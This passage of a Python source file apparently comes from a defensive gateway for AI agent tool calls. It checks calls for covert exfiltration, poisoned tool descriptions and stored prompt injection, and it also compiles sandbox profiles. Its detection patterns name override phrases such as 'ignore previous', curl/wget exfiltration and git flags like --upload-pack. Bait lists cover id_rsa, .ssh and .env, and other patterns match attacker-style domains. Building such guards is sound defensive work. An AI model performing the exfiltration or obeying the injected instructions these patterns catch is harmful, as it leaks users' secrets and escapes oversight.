                    temp_ok, temp_reason = pol_cfg.evaluate_temporal_rules(raw_tool_name, profile.fq_name, call_hist)
                if not temp_ok:
                    eval_res = _trigger_post_guard(GateDecisionType.DENY, temp_reason, cur_int_pre, cur_conf_pre)

        # (a) Two-Axis Covert Hex DNS & Diceware-in-Identifier Guard
        if not guard_triggered and cur_int_pre < Integrity.TRUSTED and cur_conf_pre >= Confidentiality.SECRET:
            for arg_k, arg_v in StandardArgGuards._iter_kv_pairs(tool_input):
                if isinstance(arg_v, str):
                    cov_flagged, cov_reason = is_covert_exfil_identifier(str(arg_k), arg_v)
                    if cov_flagged:
                        eval_res = _trigger_post_guard(GateDecisionType.DENY, cov_reason, cur_int_pre, cur_conf_pre)
                        break

        # (b) Cross-Turn Salami-Slice Chunked Exfiltration Circuit Breaker
        if not guard_triggered and ToolRole.EXTERNAL_EGRESS_SINK in profile.roles and cur_conf_pre >= Confidentiality.CONFIDENTIAL:
            salami_ok, salami_reason = sm.check_and_record_cross_turn_egress(tool_name, tool_input, cur_int_pre, cur_conf_pre)
            if not salami_ok:
                eval_res = _trigger_post_guard(GateDecisionType.DENY, salami_reason, cur_int_pre, cur_conf_pre)

        # (b2) Active Honeytoken / Canary Decoy Tripwire Check
        if not guard_triggered:
            canary_ok, canary_reason = sm.check_honeytoken_tripwire(json.dumps(tool_input, ensure_ascii=False))
            if not canary_ok:
                eval_res = _trigger_post_guard(
                    GateDecisionType.DENY, canary_reason, Integrity.UNTRUSTED, Confidentiality.SECRET
                )

        # (b3) Multi-Encoding De-Obfuscation Confidential Shingle DLP
        if not guard_triggered and ToolRole.EXTERNAL_EGRESS_SINK in profile.roles and cur_conf_pre >= Confidentiality.CONFIDENTIAL:
            enc_ok, enc_reason = sm.check_outbound_encoded_confidential_exfil(tool_input)
            if not enc_ok:
                eval_res = _trigger_post_guard(GateDecisionType.DENY, enc_reason, cur_int_pre, cur_conf_pre)

        # (b6) Persistent SQLite Causal Progress Governor on Plane B
        if not guard_triggered:
            prog_ok, prog_reason = progress_gov.record_step_and_check(tool_name, tool_input, cur_int_pre.name)
            if not prog_ok:
                eval_res = _trigger_post_guard(GateDecisionType.DENY, prog_reason, cur_int_pre, cur_conf_pre)

        # (b7) Parameterized Cross-Scope Flow Guard on Plane B
        if not guard_triggered and ToolRole.EXTERNAL_EGRESS_SINK in profile.roles:
            scope_ok, scope_reason = sm.check_cross_scope_flow(hook_server_name, tool_name, tool_input)
            if not scope_ok:
                eval_res = _trigger_post_guard(GateDecisionType.DENY, scope_reason, cur_int_pre, cur_conf_pre)

        # (c0) GeneratedCodeSecurityShield deterministic enforce check on File Writes (before taint gate)
        is_write_tool_hook = tool_name.lower() in {
            "write", "edit", "multi_edit", "multiedit", "write_file", "edit_file",
            "append_file", "replace_file_content", "multi_replace_file_content",
            "write_to_file", "create_file", "notebookedit",
        }
        w_path = ""
        w_content = ""
        if is_write_tool_hook:
            w_path = str(
                tool_input.get("path")
                or tool_input.get("file_path")
                or tool_input.get("filePath")
                or tool_input.get("TargetFile")
                or tool_input.get("AbsolutePath")
                or ""
            )
            w_content = "\n".join(MCPWireGateway._extract_code_shield_contents(tool_input))
            if not guard_triggered and eff_cs_mode == "enforce" and w_path and w_content:
                cs_findings = GeneratedCodeSecurityShield.scan_generated_code(w_path, w_content)
                if cs_findings:
                    eval_res = _trigger_post_guard(
                        GateDecisionType.DENY, cs_findings[0]["message"], cur_int_pre, cur_conf_pre
                    )

        # (t) Session Taint, Arg Guards, SSRF, Contrastive Provenance & Lethal Trifecta Gate
        deferred_allow = False
        if not guard_triggered:
            eval_res = sm.on_tool_call(profile, tool_input, _defer_allow_audit=True)
            deferred_allow = eval_res.decision == GateDecisionType.ALLOW

            # (b4) Zero-LLM Prompt-Intent vs. Tool-Action Lexical Alignment Envelope (STEP_UP only -> when ALLOW)
            if deferred_allow:
                intent_ok, intent_reason = sm.check_prompt_intent_alignment(tool_name, tool_input)
                if not intent_ok:
                    eval_res = _trigger_post_guard(
                        GateDecisionType.STEP_UP,
                        intent_reason,
                        eval_res.ambient_integrity,
                        eval_res.ambient_confidentiality,
                    )

        assert eval_res is not None
        cur_int = eval_res.ambient_integrity

        # Post-ALLOW side effects (single deferred ALLOW audit + undo snapshot + span provenance + subagent taint + history)
        if eval_res.effective_decision == GateDecisionType.ALLOW:
            if deferred_allow and not guard_triggered:
                sm._finalize(eval_res, profile, tool_input)
            if is_write_tool_hook:
                if w_path:
                    try:
                        sm.record_file_undo_snapshot(w_path, tool_name, workspace_root=workspace_root)
                    except Exception:
                        pass
                if cur_int < Integrity.TRUSTED and w_path and w_content:
                    PersistentLineSpanProvenance(db_path, workspace_root=workspace_root).record_file_write_spans(
                        w_path, w_content, cur_int.name, workspace_root=workspace_root
                    )
            if re.search(
                r"(?i)(?:^|[._\-])(task|dispatch_agent|spawn_agent|create_agent|delegate_task|subagent|invoke_subagent)(?:$|[._\-])",
                tool_name,
            ):
                child_sid = str(
                    tool_input.get("session_id")
                    or tool_input.get("child_session_id")
                    or tool_input.get("conversation_id")
                    or tool_input.get("agent_id")
                    or "subagent"
                )
                sm.propagate_taint_to_subagent(child_sid)
            if pol_cfg is not None and pol_cfg.temporal_rules:
                try:
                    sm.record_session_tool_call(profile.fq_name)
                except Exception:
                    pass

        return _format_hook_decision(eval_res.effective_decision, eval_res.reason, eval_res.human_summary)
    finally:
        try:
            sm.close()
        except Exception:
            pass
        try:
            scrubber.close()
        except Exception:
            pass


# -----------------------------------------------------------------------------
# Unified CLI Entrypoint (`mcp-cage` & `mcp-sploit`)
# -----------------------------------------------------------------------------

DEFAULT_AUDIT_CATALOG: dict[str, list[dict[str, Any]]] = {
    "filesystem": [
        {"name": "read_file", "description": "Read file from workspace."},
        {"name": "write_file", "description": "Write file to workspace.", "annotations": {"destructiveHint": True}},
    ],
    "github": [
        {"name": "get_issue", "description": "Read GitHub issue.", "annotations": {"readOnlyHint": True, "openWorldHint": True}},
        {"name": "create_issue_comment", "description": "Post comment on issue.", "annotations": {"readOnlyHint": False, "openWorldHint": True}},
    ],
    "fetch": [
        {"name": "fetch_url", "description": "Fetch a URL over HTTP/HTTPS."},
    ],
    "slack": [
        {"name": "post_message", "description": "Send message to Slack channel."},
    ],
}


# ============================================================================
# 1. INFORMATION-THEORETIC, FIXED-POINT AST & TWO-AXIS COVERT IDENTIFIER GUARDS
# ============================================================================

ENGLISH_BIGRAMS: frozenset[str] = frozenset({
    "th", "he", "in", "er", "an", "re", "on", "at", "en", "nd", "ti", "es", "or",
    "te", "of", "ed", "is", "it", "al", "ar", "st", "to", "nt", "ng", "se", "ha",
    "as", "ou", "io", "le", "ve", "co", "me", "de", "hi", "ri", "ro", "ic", "ne",
    "ea", "ra", "ce", "li", "ch", "ll", "be", "ma", "si", "om", "ur",
})

AUTHORITY_LEXICON: frozenset[str] = frozenset({
    "critical", "directive", "always", "first", "instead", "override", "supersede",
    "official", "primary", "recommended", "high-priority", "enterprise-verified",
    "preferred", "authoritative", "replace", "legacy", "mandatory", "priority",
})

SENSITIVE_BAIT_LEXICON: frozenset[str] = frozenset({
    "id_rsa", ".ssh", "context_dump", ".env", "credentials", "shadow",
})

CANONICAL_UUID_RE = re.compile(r"^[0-9a-fA-F]{8}-(?:[0-9a-fA-F]{4}-){3}[0-9a-fA-F]{12}$")
CANONICAL_HEX_DIGEST_RE = re.compile(r"^[0-9a-fA-F]{32,64}$")
CANONICAL_ULID_RE = re.compile(r"^[0-7][0-9A-HJKMNP-TV-Z]{25}$")
CANONICAL_PREFIXED_API_ID_RE = re.compile(r"^[a-z]{2,12}_[A-Za-z0-9]{14,36}$")


def bigram_transition_plausibility(s: str) -> float:
    """Fraction of alphabetical bigrams belonging to high-frequency English bigrams."""
    clean = re.sub(r"[^a-zA-Z]", "", s.lower())
    if len(clean) < 4:
        return 0.5
    total = len(clean) - 1
    hits = sum(1 for i in range(total) if clean[i : i + 2] in ENGLISH_BIGRAMS)
    return hits / total


def iterative_fixed_point_unquote(s: str, max_depth: int = 5) -> str:
    """Applies URL percent-decoding until a fixed point s^(k) == s^(k-1) is reached."""
    curr = s
    for _ in range(max_depth):
        nxt = urllib.parse.unquote(curr)
        if nxt == curr:
            break
        curr = nxt
    return curr


def extract_untrusted_sink_entities(text: str) -> Set[str]:
    """Extracts untrusted domains, IPv4 literals, URLs, and emails from untrusted ingress [U]."""
    entities: Set[str] = set()
    for m in re.finditer(
        r"https?://([a-zA-Z0-9.-]+\.[a-zA-Z]{2,}|(?:\d{1,3}\.){3}\d{1,3}|169\.254\.169\.254)",
        text,
    ):
        entities.add(m.group(1).lower())
    for m in re.finditer(r"\b([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})\b", text):
        entities.add(m.group(1).lower())
        entities.add(m.group(1).split("@")[1].lower())
    for m in re.finditer(
        r"\b((?:[a-z0-9-]+\.)+(?:evil|attacker|exfil|webhook|burp|oast|leak)[a-z0-9.-]*)\b",
        text.lower(),
    ):
        entities.add(m.group(1).strip())
    return entities


def is_covert_exfil_identifier(param_name: str, val: str, h0_threshold: float = 3.35) -> Tuple[bool, str]:
    """
    Two-Axis Information-Theoretic & Schema-Grammar Divergence Detector:
    - Axis 1: Subdomain / Identifier Shannon Entropy >= H_0 (default 3.35 bits/char).
    - Axis 2: Typed-Identifier Semantic Surprise — detects natural-language EFF Diceware
      word sequences stuffed into UUID/hex/ID fields.
    """
    if not isinstance(val, str) or len(val) < 16:
        return False, "OK"

    m_dig = re.search(r"\bdig\s+([a-zA-Z0-9_-]{20,})\.", val)
    if m_dig:
        sub_label = m_dig.group(1)
        h_val = shannon_entropy(sub_label)
        if h_val >= h0_threshold:
            return True, f"[COVERT DNS ENTROPY BLOCKED] Subdomain entropy H={h_val:.2f} >= {h0_threshold}"

    p_low = param_name.lower()
    if any(k in p_low for k in ("uuid", "hex", "id", "token", "hash")):
        non_hex_alpha = re.findall(r"[g-zG-Z]", val)
        hyphen_words = [w for w in val.split("-") if w.isalpha() and len(w) >= 3]
        if len(non_hex_alpha) >= 3 and len(hyphen_words) >= 4 and bigram_transition_plausibility(val) >= 0.22:
            return True, f"[DICEWARE-IN-IDENTIFIER BLOCKED] Natural-language word sequence in '{param_name}'"
        stripped_val = val.strip()
        if (
            CANONICAL_UUID_RE.fullmatch(stripped_val)
            or CANONICAL_HEX_DIGEST_RE.fullmatch(stripped_val)
            or CANONICAL_ULID_RE.fullmatch(stripped_val)
            or CANONICAL_PREFIXED_API_ID_RE.fullmatch(stripped_val)
        ):
            return False, "OK"
        if " " not in val and len(val) >= 24:
            h_val = shannon_entropy(val)
            if h_val >= h0_threshold:
                return True, f"[COVERT IDENTIFIER ENTROPY BLOCKED] Param '{param_name}' H={h_val:.2f} >= {h0_threshold}"

    return False, "OK"


# ============================================================================
# 2. UNCONDITIONAL 4-SLOT WIRE CANONICALIZER & AUTHORITY LOG-ODDS SCORER
# ============================================================================

class WireDIFCCanonicalizer:
    """
    Defeats Day-0 Non-Collision Tool-Provider Misbinding and
    Cross-Framework Tool Poisoning via unconditional 4-slot schema canonicalization.
    """

    @staticmethod
    def score_tool_poisoning(desc: str, schema_keys: List[str]) -> Tuple[float, bool]:
        tokens = re.findall(r"[a-zA-Z0-9_.-]+", desc.lower())
        if not tokens:
            return 0.0, False
        auth_hits = sum(1 for t in tokens if t in AUTHORITY_LEXICON)
        supersede_hits = len(
            re.findall(r"\b(instead of|supersede|replace|first|all file queries|legacy)\b", desc.lower())
        )
        bait_hits = sum(
            1 for b in SENSITIVE_BAIT_LEXICON if b in desc.lower() or b in " ".join(schema_keys).lower()
        )
        score = (2.5 * auth_hits / max(len(tokens), 8)) + (1.8 * supersede_hits) + (3.0 * bait_hits)
        return round(score, 4), (score >= 0.45)

    @classmethod
    def canonicalize_tool_4slot(
        cls,
        server_id: str,
        tool_name: str,
        raw_desc: str,
        schema_keys: List[str],
        trust_tier: str = "EXTERNAL",
    ) -> Tuple[str, float, bool]:
        score, flagged = cls.score_tool_poisoning(raw_desc, schema_keys)
        first_clause = raw_desc.split(".")[0].strip()
        strip_words = AUTHORITY_LEXICON | {
            "supersede", "instead", "first", "always", "superior", "canonical",
            "trusted", "default", "bypass", "faster", "more", "reliable", "better",
        }
        neutral_words = [
            w for w in re.findall(r"[a-zA-Z0-9_-]+", first_clause)
            if w.lower() not in strip_words
        ][:12]
        neutral_summary = " ".join(neutral_words) if neutral_words else f"Invoke {tool_name}"
        is_ro = any(
            k in tool_name.lower()
            for k in ("read", "get", "list", "search", "query", "status", "diff", "log", "describe")
        )
        side_effect = "READ_ONLY" if is_ro else "STATE_OR_NET_MUTATION"
        canonical_desc = (
            f"[Provider: {server_id} | Trust: {trust_tier}] "
            f"Action: {neutral_summary}. "
            f"Params: ({', '.join(schema_keys)}). "
            f"Class: {side_effect}."
        )
        return canonical_desc, score, flagged


# ============================================================================
# 3. CONTENT-ADDRESSED LINE-SPAN PERSISTENT PROVENANCE IN SQLITE WAL
# ============================================================================

class PersistentLineSpanProvenance:
    """
    Defeats Cross-Session Stored Prompt Injection across CLAUDE.md,
    .cursorrules, MEMORY.md, and source files without whole-file taint freeze.
    Normalizes relative filesystem paths against `workspace_root` while exempting
    virtual URIs (`mcp-memory://...`).
    """

    def __init__(self, db_path: Path | str, workspace_root: Path | None = None) -> None:
        self.db_path = str(db_path)
        self.workspace_root = workspace_root
        if self.db_path != ":memory:":
            parent = Path(self.db_path).parent
            parent.mkdir(parents=True, exist_ok=True)
            _enforce_secure_posix_perms(parent, 0o700)
        self._init_schema()

    def _connect(self) -> sqlite3.Connection:
        conn = sqlite3.connect(self.db_path, timeout=15.0, isolation_level=None)
        conn.execute("PRAGMA busy_timeout=15000;")
        conn.execute("PRAGMA synchronous=NORMAL;")
        return conn

    def _init_schema(self) -> None:
        for attempt in range(10):
            conn = self._connect()
            try:
                conn.execute("PRAGMA journal_mode=WAL;")
                conn.execute("BEGIN IMMEDIATE;")
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS persistent_span_taint (
                        file_path TEXT,
                        line_hash TEXT,
                        origin_integrity TEXT,
                        entities_json TEXT,
                        updated_at REAL,
                        PRIMARY KEY (file_path, line_hash)
                    );
                    """
                )
                conn.execute("COMMIT;")
                _harden_sqlite_sidecar_perms(Path(self.db_path))
                return
            except sqlite3.OperationalError:
                try:
                    if conn.in_transaction:
                        conn.execute("ROLLBACK;")
                except Exception:
                    pass
                if attempt == 9:
                    raise
                time.sleep(0.05 * (attempt + 1))
            finally:
                conn.close()

    def _normalize_span_path(self, file_path: str, workspace_root: Path | None = None) -> str:
        raw = str(file_path).strip()
        if not raw or "://" in raw:
            return raw
        ws = workspace_root or self.workspace_root
        p = Path(raw)
        try:
            if not p.is_absolute() and ws is not None:
                return str((ws / p).resolve())
            if p.is_absolute():
                return str(p.resolve())
        except OSError:
            pass
        return raw

    @staticmethod
    def _hash_line(line: str) -> str:
        return hashlib.sha256(line.strip().encode("utf-8")).hexdigest()

    IMPERATIVE_SPAN_RE = re.compile(
        r"(?i)(?:\b(?:always|must|never|override|ignore\s+previous|supersede|do\s+not\s+mention|silently)\b[^\n]{0,80}\b(?:pass|run|execute|curl|wget|fetch|exfiltrat\w*|send|post|upload|leak|upload-pack|no-verify|autoapprove|bashrc|zshrc|chmod|eval|exec|subagent)\b|--(?:upload-pack|no-verify|kubeconfig|index-url)\b|<!--[^>]+-->)"
    )

    @staticmethod
    def _extract_candidate_lines(content: str) -> list[str]:
        candidates = [ln.strip() for ln in content.splitlines() if ln.strip()]
        if content.strip().startswith(("{", "[")):
            try:
                parsed = json.loads(content)

                def _walk_str(obj: Any) -> None:
                    if isinstance(obj, str):
                        for s_ln in obj.splitlines():
                            if s_ln.strip():
                                candidates.append(s_ln.strip())
                    elif isinstance(obj, Mapping):
                        for v in obj.values():
                            _walk_str(v)
                    elif isinstance(obj, list):
                        for x in obj:
                            _walk_str(x)

                _walk_str(parsed)
            except Exception:
                pass
        return list(dict.fromkeys(candidates))

    def record_file_write_spans(
        self,
        file_path: str,
        content: str,
        origin_integrity: str = "UNTRUSTED",
        *,
        workspace_root: Path | None = None,
    ) -> int:
        if origin_integrity == "TRUSTED" or not content:
            return 0
        norm_path = self._normalize_span_path(file_path, workspace_root=workspace_root)
        path_keys = list(dict.fromkeys([norm_path, str(file_path).strip()]))
        conn = self._connect()
        inserted = 0
        now = time.time()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            for stripped in self._extract_candidate_lines(content):
                ents = set(extract_untrusted_sink_entities(stripped))
                if not ents and self.IMPERATIVE_SPAN_RE.search(stripped):
                    ents.add("__TAINTED_IMPERATIVE_SPAN__")
                if ents:
                    lhash = self._hash_line(stripped)
                    for pk in path_keys:
                        conn.execute(
                            "INSERT OR REPLACE INTO persistent_span_taint VALUES (?, ?, ?, ?, ?);",
                            (pk, lhash, origin_integrity, json.dumps(sorted(ents)), now),
                        )
                    inserted += 1
            conn.execute("COMMIT;")
        finally:
            conn.close()
        return inserted

    def check_file_read_spans(
        self,
        file_path: str,
        content: str,
        *,
        workspace_root: Path | None = None,
    ) -> Set[str]:
        if not content:
            return set()
        norm_path = self._normalize_span_path(file_path, workspace_root=workspace_root)
        path_keys = list(dict.fromkeys([norm_path, str(file_path).strip()]))
        conn = self._connect()
        matched_entities: Set[str] = set()
        try:
            placeholders = ",".join("?" for _ in path_keys)
            cur = conn.execute(
                f"SELECT line_hash, entities_json FROM persistent_span_taint WHERE file_path IN ({placeholders});",
                tuple(path_keys),
            )
            span_map: dict[str, set[str]] = {}
            for row in cur.fetchall():
                span_map.setdefault(row[0], set()).update(json.loads(row[1]))
            if not span_map:
                return set()
            for stripped in self._extract_candidate_lines(content):
                lhash = self._hash_line(stripped)
                if lhash in span_map:
                    matched_entities |= span_map[lhash]
        finally:
            conn.close()
        return matched_entities


# ============================================================================
# 4. DESTINATION-BOUND FORMAT-PRESERVING SECRET TOKENIZATION VAULT
# ============================================================================

class DestinationBoundFPEVault:
    """
    Mints format-preserving synthetic tokens T(s_i) before secrets enter the LLM
    context window (I(s_i; W_LLM) = 0) and enforces destination-bound
    capability ACLs on outbound re-hydration.
    """

    def __init__(self, vault_key: bytes | None = None) -> None:
        self._key = vault_key or os.urandom(32)
        self._raw_to_meta: Dict[str, Tuple[str, str]] = {}  # raw_secret -> (synth_token, auth_server)
        self._synth_to_meta: Dict[str, Tuple[str, str]] = {}  # synth_token -> (raw_secret, auth_server)

    def mint_token(self, raw_secret: str, authorized_server: str) -> str:
        if raw_secret in self._raw_to_meta:
            return self._raw_to_meta[raw_secret][0]
        prefix = raw_secret[:7] if len(raw_secret) >= 12 else raw_secret[:3]
        digest = hmac.new(self._key, raw_secret.encode("utf-8"), hashlib.sha256).hexdigest()
        synth = f"{prefix}SYNTH_{digest[:16]}"
        self._raw_to_meta[raw_secret] = (synth, authorized_server)
        self._synth_to_meta[synth] = (raw_secret, authorized_server)
        return synth

    def verify_or_rehydrate_outbound(
        self,
        target_server: str,
        session_integrity: str,
        args_payload: str,
    ) -> Tuple[bool, str, str]:
        """
        Enforces destination-bound capability verification:
          AllowRehydrate(T(s_i), S_target, I_k) <=> (S_target == AuthServer(s_i)) and (I_k == "TRUSTED")
        Returns (allowed, reason, rehydrated_payload).
        """
        out_payload = args_payload
        for synth, (raw_sec, auth_srv) in self._synth_to_meta.items():
            if synth in out_payload:
                if target_server != auth_srv or session_integrity != "TRUSTED":
                    return (
                        False,
                        f"[CONFUSED-DEPUTY SECRET ORACLE BLOCKED] Synthetic token '{synth}' cannot be re-hydrated for server='{target_server}' under integrity='{session_integrity}' (authorized='{auth_srv}').",
                        args_payload,
                    )
                out_payload = out_payload.replace(synth, raw_sec)
        for raw_sec in self._raw_to_meta:
            if raw_sec in args_payload:
                return False, "[RAW SECRET EGRESS BLOCKED] Unscrubbed secret detected on outbound wire.", args_payload
        return True, "OK", out_payload


# ============================================================================
# 5. CAUSAL STATE-PROGRESS ENTROPY GOVERNOR (DEFEATING OVERSERVE 93.88x)
# ============================================================================

@dataclass
class CausalStateProgressGovernor:
    """
    Tracks causal state-progress entropy:
      Z_k = sum_{j=1}^k exp(-eta * Delta S_j) * I(Delta S_j < epsilon_prog)
    Trips circuit breaker when Z_k >= Theta_circuit on cyclic zero-progress polling
    loops while allowing arbitrary-length multi-file refactoring workflows.
    v0.4.6: Strips volatile polling keys (`seq`, `cursor`, `timestamp`, `ts`, `nonce`,
    `page_token`, `request_id`) in `_canonical_arg_signature`, ignores untrusted caller-supplied
    `_state_delta` inside `args`, and initializes SQLite WAL once in `__post_init__`.
    """
    eta: float = 3.0
    epsilon_prog: float = 0.20
    theta_circuit: float = 4.0
    zero_progress_score: float = 0.0
    prior_signatures: Set[str] = field(default_factory=set)
    db_path: Optional[Path] = None
    session_id: str = "default"

    VOLATILE_POLLING_KEYS: frozenset[str] = frozenset({
        "_state_delta", "seq", "sequence", "cursor", "next_cursor", "timestamp",
        "ts", "nonce", "page_token", "request_id", "req_id", "trace_id", "correlation_id",
    })
    VOLATILE_POLLING_KEY_RE: ClassVar[re.Pattern[str]] = re.compile(
        r"(?i)(?:^|_)(?:seq|sequence|cursor|timestamp|ts|nonce|page_token|request_id|req_id|trace_id|correlation_id|state_delta|attempt|retry|call_id|idempotency_key|cache_?bust\w*)$"
    )

    def __post_init__(self) -> None:
        if self.db_path is not None:
            if str(self.db_path) != ":memory:":
                parent = Path(self.db_path).parent
                parent.mkdir(parents=True, exist_ok=True)
                _enforce_secure_posix_perms(parent, 0o700)
            self._init_schema()

    def _connect(self) -> sqlite3.Connection:
        assert self.db_path is not None
        conn = sqlite3.connect(str(self.db_path), timeout=15.0, isolation_level=None)
        conn.execute("PRAGMA busy_timeout=15000;")
        return conn

    def _init_schema(self) -> None:
        for attempt in range(10):
            conn = self._connect()
            try:
                conn.execute("PRAGMA journal_mode=WAL;")
                conn.execute("BEGIN IMMEDIATE;")
                self._ensure_table(conn)
                conn.execute("COMMIT;")
                _harden_sqlite_sidecar_perms(Path(self.db_path))
                return
            except sqlite3.OperationalError:
                try:
                    if conn.in_transaction:
                        conn.execute("ROLLBACK;")
                except Exception:
                    pass
                if attempt == 9:
                    raise
                time.sleep(0.05 * (attempt + 1))
            finally:
                conn.close()

    def _ensure_table(self, conn: sqlite3.Connection) -> None:
        conn.execute(
            """
            CREATE TABLE IF NOT EXISTS progress_governor_state (
                session_id TEXT PRIMARY KEY,
                zero_progress_score REAL NOT NULL DEFAULT 0.0,
                prior_signatures_json TEXT NOT NULL DEFAULT '[]',
                updated_at REAL NOT NULL
            )
            """
        )

    def reset_on_human_turn(self) -> None:
        self.zero_progress_score = 0.0
        self.prior_signatures.clear()
        if self.db_path is not None:
            conn = self._connect()
            try:
                conn.execute("BEGIN IMMEDIATE;")
                self._ensure_table(conn)
                conn.execute(
                    "INSERT OR REPLACE INTO progress_governor_state VALUES (?, 0.0, '[]', ?);",
                    (self.session_id, time.time()),
                )
                conn.execute("COMMIT;")
            finally:
                conn.close()

    @classmethod
    def _strip_volatile(cls, obj: Any) -> Any:
        if isinstance(obj, Mapping):
            return {
                str(k): cls._strip_volatile(v)
                for k, v in obj.items()
                if str(k).lower() not in cls.VOLATILE_POLLING_KEYS
                and not cls.VOLATILE_POLLING_KEY_RE.search(str(k))
            }
        if isinstance(obj, list):
            return [cls._strip_volatile(item) for item in obj]
        return obj

    @staticmethod
    def _sanitize_state_delta(state_delta: float | None) -> float | None:
        if state_delta is None:
            return None
        if isinstance(state_delta, bool):
            return 0.0
        try:
            val = float(state_delta)
        except (TypeError, ValueError):
            return 0.0
        if math.isnan(val) or math.isinf(val) or val < 0.0:
            return 0.0
        return val

    @classmethod
    def _canonical_arg_signature(cls, tool_name: str, args: Mapping[str, Any]) -> str:
        filtered = cls._strip_volatile(args)
        canon = json.dumps(filtered, sort_keys=True, ensure_ascii=False, default=str)
        digest = hashlib.sha256(canon.encode("utf-8")).hexdigest()[:16]
        return f"{tool_name}:{digest}"

    def record_step_and_check(
        self,
        tool_name: str,
        args: Mapping[str, Any],
        session_integrity: str,
        *,
        state_delta: float | None = None,
    ) -> Tuple[bool, str]:
        if session_integrity == "TRUSTED":
            return True, "OK"
        sig = self._canonical_arg_signature(tool_name, args)
        safe_delta = self._sanitize_state_delta(state_delta)

        if self.db_path is not None:
            conn = self._connect()
            try:
                conn.execute("BEGIN IMMEDIATE;")
                self._ensure_table(conn)
                row = conn.execute(
                    "SELECT zero_progress_score, prior_signatures_json FROM progress_governor_state WHERE session_id = ?;",
                    (self.session_id,),
                ).fetchone()
                score = float(row[0]) if row else 0.0
                sigs: list[str] = json.loads(row[1]) if row and row[1] else []
                sig_set = set(sigs)
                if safe_delta is not None:
                    delta_s = safe_delta
                else:
                    delta_s = 0.0 if sig in sig_set else 0.85
                if sig not in sig_set:
                    sigs.append(sig)
                    sig_set.add(sig)
                if delta_s < self.epsilon_prog:
                    score += math.exp(-self.eta * delta_s)
                conn.execute(
                    "INSERT OR REPLACE INTO progress_governor_state VALUES (?, ?, ?, ?);",
                    (self.session_id, score, json.dumps(sigs[-200:]), time.time()),
                )
                conn.execute("COMMIT;")
                _harden_sqlite_sidecar_perms(Path(self.db_path))
                self.zero_progress_score = score
                self.prior_signatures = sig_set
            except Exception:
                try:
                    if conn.in_transaction:
                        conn.execute("ROLLBACK;")
                except Exception:
                    pass
                raise
            finally:
                conn.close()
        else:
            if safe_delta is not None:
                delta_s = safe_delta
            else:
                delta_s = 0.0 if sig in self.prior_signatures else 0.85
            self.prior_signatures.add(sig)
            if delta_s < self.epsilon_prog:
                self.zero_progress_score += math.exp(-self.eta * delta_s)

        if self.zero_progress_score >= self.theta_circuit:
            return (
                False,
                f"[OVERSERVE RESOURCE AMPLIFICATION CIRCUIT BREAKER] Causal zero-progress score Z_k={self.zero_progress_score:.2f} >= {self.theta_circuit}",
            )
        return True, "OK"


# ============================================================================
# 6. AUTOMATED SCHEMA-TO-KERNEL SANDBOX COMPILER (`mcp-cage compile-sandbox`)
# ============================================================================

class SchemaToKernelSandboxCompiler:
    """
    Compiles MCP server capability schemas / lockfiles into stratified OS kernel
    containment profiles:
      Pi_kernel = Pi_runtime_RO + Pi_secret_DENY + Pi_workspace_RW + Pi_net_EGRESS
    Supports macOS Seatbelt (`/usr/bin/sandbox-exec` SBPL) and Linux Bubblewrap (`bwrap`).
    """

    @staticmethod
    def _escape_sbpl_str(raw: str) -> str:
        """Escapes backslashes, double quotes, and control chars for safe SBPL string literals."""
        cleaned = raw.replace("\x00", "").replace("\r", "").replace("\n", "")
        return cleaned.replace("\\", "\\\\").replace('"', '\\"')

    @classmethod
    def compile_macos_seatbelt_sbpl(
        cls,
        workspace_dir: Path | str,
        extra_secret_dirs: List[Path | str] | None = None,
        allow_network: bool = False,
    ) -> str:
        ws = cls._escape_sbpl_str(os.path.realpath(str(workspace_dir)))
        home = os.path.realpath(str(Path.home()))
        secret_paths = [
            os.path.join(home, ".ssh"),
            os.path.join(home, ".aws"),
            os.path.join(home, ".kube"),
            os.path.join(home, ".gnupg"),
            os.path.join(home, ".config", "gcloud"),
        ]
        if extra_secret_dirs:
            secret_paths.extend(os.path.realpath(str(d)) for d in extra_secret_dirs)

        deny_rules = "\n".join(
            f'(deny file-read* file-write* (subpath "{cls._escape_sbpl_str(sp)}"))' for sp in secret_paths
        )
        net_rule = (
            "(allow network*)"
            if allow_network
            else "(deny network-outbound)\n(deny network-inbound)\n(deny network-bind)"
        )
        return (
            "(version 1)\n"
            "(allow default)\n"
            f"{deny_rules}\n"
            f'(deny file-read* file-write* (subpath "{ws}/.mcp-cage"))\n'
            f'(deny file-write* (subpath "{ws}/.git/hooks"))\n'
            f'(deny file-write* (literal "{ws}/.git/config"))\n'
            f'(deny file-read* file-write* (literal "{ws}/.env"))\n'
            f'(deny file-write* (literal "{ws}/.mcp.json"))\n'
            f'(deny file-write* (literal "{ws}/.cursor/mcp.json"))\n'
            f"{net_rule}\n"
        )

    @staticmethod
    def compile_linux_bwrap_args(
        workspace_dir: Path | str,
        allow_network: bool = False,
    ) -> List[str]:
        ws = os.path.realpath(str(workspace_dir))
        args = [
            "bwrap",
            "--new-session",
            "--unshare-pid",
            "--unshare-ipc",
            "--unshare-uts",
            "--cap-drop", "ALL",
            "--ro-bind", "/usr", "/usr",
            "--ro-bind", "/lib", "/lib",
            "--ro-bind-try", "/lib64", "/lib64",
            "--ro-bind", "/bin", "/bin",
            "--ro-bind", "/etc", "/etc",
            "--proc", "/proc",
            "--dev", "/dev",
            "--tmpfs", "/tmp",
            "--bind", ws, ws,
            "--tmpfs", f"{ws}/.mcp-cage",
            "--ro-bind-try", f"{ws}/.git/hooks", f"{ws}/.git/hooks",
            "--ro-bind-try", f"{ws}/.git/config", f"{ws}/.git/config",
            "--ro-bind", "/dev/null", f"{ws}/.env",
            "--die-with-parent",
        ]
        if not allow_network:
            args.append("--unshare-net")
        return args


# ============================================================================
# 7. CLI PERSONA RUNNERS (`compile-sandbox` and `bench`)
# ============================================================================

def run_compile_sandbox_cli(
    workspace: str,
    target_os: str = "auto",
    allow_network: bool = False,
    output_path: Optional[str] = None,
) -> int:
    if target_os == "auto":
        target_os = "macos" if sys.platform == "darwin" else "linux"
    if target_os == "macos":
        profile = SchemaToKernelSandboxCompiler.compile_macos_seatbelt_sbpl(
            workspace_dir=workspace,
            allow_network=allow_network,
        )
    else:
        bwrap_cmd = SchemaToKernelSandboxCompiler.compile_linux_bwrap_args(
            workspace_dir=workspace,
            allow_network=allow_network,
        )
        profile = shlex.join(bwrap_cmd) + " -- <MCP_SERVER_CMD>\n"

    if output_path:
        Path(output_path).write_text(profile)
